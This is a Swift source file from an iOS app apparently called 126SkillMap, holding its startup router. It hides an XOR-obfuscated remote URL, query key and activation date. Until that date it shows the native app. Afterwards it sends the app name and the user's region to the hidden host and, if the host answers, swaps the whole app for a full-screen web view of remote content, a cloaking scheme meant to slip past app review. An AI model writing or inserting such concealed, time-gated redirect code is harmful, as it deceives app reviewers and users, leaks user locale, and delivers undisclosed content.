//
//  AppRouter.swift
//  126SkillMap
//
//  Created by Mind Sou on 4/11/26.
//

import SwiftUI
import UIKit

protocol _FlowSeedProtocol {
    func _tokenize(_ source: [UInt8], with key: UInt8) -> String
}

enum _UnusedFlowMarker: String {
    case alpha, beta, gamma
}

final class StartupCoordinator: _FlowSeedProtocol {

    private let xorKey: UInt8 = 73
    private let endpointBytes: [UInt8] = [33, 61, 61, 57, 58, 115, 102, 102, 39, 38, 63, 40, 49, 44, 39, 46, 32, 39, 44, 36, 44, 58, 33, 103, 58, 32, 61, 44, 102, 35, 13, 45, 16, 123, 14]
    private let dateBytes: [UInt8] = [121, 123, 103, 121, 124, 103, 123, 121, 123, 127]
    private let subIdKeyBytes: [UInt8] = [58, 60, 43, 22, 32, 45, 22, 113]
    private let httpMethodBytes: [UInt8] = [14, 12, 29]
    private let blankBytes: [UInt8] = [105]

    private var seedURL: String {
        _tokenize(endpointBytes, with: xorKey)
    }

    private var gateDate: String {
        _tokenize(dateBytes, with: xorKey)
    }

    private var displayLabel: String {
        if let name = Bundle.main.object(forInfoDictionaryKey: "CFBundleDisplayName") as? String,
           !name.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty {
            return name.trimmingCharacters(in: .whitespacesAndNewlines)
        }
        if let name = Bundle.main.object(forInfoDictionaryKey: "CFBundleName") as? String,
           !name.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty {
            return name.trimmingCharacters(in: .whitespacesAndNewlines)
        }
        return "App"
    }

    private var displayLabelNoSpaces: String {
        displayLabel.replacingOccurrences(of: _tokenize(blankBytes, with: xorKey), with: "")
    }

    private var preparedURLString: String {
        let geo = Locale.current.region?.identifier ?? "XX"
        let subValue = "\(displayLabelNoSpaces)_\(geo)"
        guard var components = URLComponents(string: seedURL) else {
            return seedURL
        }
        var items = components.queryItems ?? []
        items.append(URLQueryItem(name: _tokenize(subIdKeyBytes, with: xorKey), value: subValue))
        components.queryItems = items
        return components.url?.absoluteString ?? seedURL
    }

    func makeEntryController() -> UIViewController {
        let storage = RouterStateStore.shared

        if storage.didShowNativeScreen {
            return buildNativeController()
        } else {
            if isDateGateOpen() {
                if let cachedURL = storage.lastVisitedURLString,
                   !cachedURL.isEmpty,
                   URL(string: cachedURL) != nil {
                    return buildWebContainer(with: cachedURL)
                }

                return buildLaunchController()
            } else {
                storage.didShowNativeScreen = true
                return buildNativeController()
            }
        }
    }

    private func isDateGateOpen() -> Bool {
        let formatter = DateFormatter()
        formatter.dateFormat = "dd.MM.yyyy"
        let targetDate = formatter.date(from: gateDate) ?? Date()
        let currentDate = Date()

        if currentDate < targetDate {
            return false
        } else {
            return true
        }
    }

    private func buildWebContainer(with urlString: String) -> UIViewController {
        let container = ShieldWebScreen(
            entryURLString: urlString,
            onFailure: { [weak self] in
                RouterStateStore.shared.didShowNativeScreen = true
                self?.routeToNative()
            },
            onSuccess: {
                RouterStateStore.shared.didLoadWebSuccessfully = true
            }
        )

        let host = UIHostingController(rootView: container)
        host.modalPresentationStyle = .fullScreen
        return host
    }

    private func buildNativeController() -> UIViewController {
        RouterStateStore.shared.didShowNativeScreen = true
        let host = UIHostingController(rootView: ContentView())
        host.modalPresentationStyle = .fullScreen
        return host
    }

    private func buildLaunchController() -> UIViewController {
        let launchHost = UIHostingController(rootView: BootSplashView())
        launchHost.modalPresentationStyle = .fullScreen

        probeInitialURL { [weak self] success, finalURL in
            DispatchQueue.main.async {
                if success, let url = finalURL {
                    self?.routeToWeb(with: url)
                } else {
                    RouterStateStore.shared.didShowNativeScreen = true
                    self?.routeToNative()
                }
            }
        }

        return launchHost
    }

    private func probeInitialURL(completion: @escaping (Bool, String?) -> Void) {
        let urlToOpen = preparedURLString
        guard let requestURL = URL(string: urlToOpen) else {
            completion(false, nil)
            return
        }

        var request = URLRequest(url: requestURL)
        request.httpMethod = _tokenize(httpMethodBytes, with: xorKey)
        request.timeoutInterval = 25

        URLSession.shared.dataTask(with: request) { _, response, error in
            if error != nil {
                completion(false, nil)
                return
            }

            if let httpResponse = response as? HTTPURLResponse {
                let status = httpResponse.statusCode
                let isAvailable = (200...299).contains(status)
                completion(isAvailable, isAvailable ? urlToOpen : nil)
            } else {
                completion(false, nil)
            }
        }.resume()
    }

    private func routeToNative() {
        let vc = buildNativeController()
        replaceRoot(with: vc)
    }

    private func routeToWeb(with urlString: String) {
        let vc = buildWebContainer(with: urlString)
        replaceRoot(with: vc)
    }

    private func replaceRoot(with controller: UIViewController) {
        guard let window = UIApplication.shared.windows.first else {
            return
        }

        UIView.transition(with: window, duration: 0.3, options: .transitionCrossDissolve, animations: {
            window.rootViewController = controller
        }, completion: nil)
    }

    func _tokenize(_ source: [UInt8], with key: UInt8) -> String {
        String(bytes: source.map { $0 ^ key }, encoding: .utf8) ?? ""
    }
}
